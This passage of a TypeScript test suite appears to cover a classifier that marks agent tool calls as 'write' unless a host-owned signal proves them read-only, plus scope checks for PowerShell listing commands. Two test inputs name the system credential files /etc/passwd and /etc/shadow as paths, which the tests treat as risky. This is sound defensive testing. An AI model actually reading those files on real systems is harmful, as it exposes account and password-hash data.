    expect(signals({ finalInput: { path: "/etc/passwd" } })).toBe("write");
    expect(signals({ finalInput: { file_path: "/etc/shadow" } })).toBe("write");
  });

  it("classifies a contained path as write too (no auto-classify-down)", () => {
    expect(signals({ finalInput: { path: `${TMP}/workspace/file.txt` } })).toBe("write");
  });

  it("does not classify down on a read-flavoured path call", () => {
    // A read-looking non-shell call has no host-owned read-only PROOF: `mode` is plugin-supplied text, not a host signal. Default-strict wins.
    expect(signals({ finalInput: { path: `${TMP}/a.txt`, mode: "read" } })).toBe("write");
    expect(signals({ finalInput: { nested: { path: `${TMP}/a.txt` } } })).toBe("write");
  });
});

describe("inspectHostRisk — default-strict baseline", () => {
  it("returns write when no host-owned signal proves read-only", () => {
    expect(signals({ finalInput: { foo: "bar" } })).toBe("write");
    expect(signals({ finalInput: {} })).toBe("write");
  });

  it("does NOT consult any declared category — only host-owned signals", () => {
    expect(signals({ finalInput: { note: "hello" } })).toBe("write");
  });
});

describe("read-only command language scope", () => {
  it.each(["Get-ChildItem", "gci", "dir", "Get-ChildItem -Path src -Recurse -Depth 2", "gci -r src", "gci -s src", "gci -LiteralPath src -File", "dir -Filter *.ts -Force"])("keeps cmdlet proof specific to its command language: %s", command => {
    expect(isReadOnlyCommand(command, undefined, "powershell")).toBe(true);
    expect(isReadOnlyCommand(command, undefined, "bash")).toBe(false);
  });
});
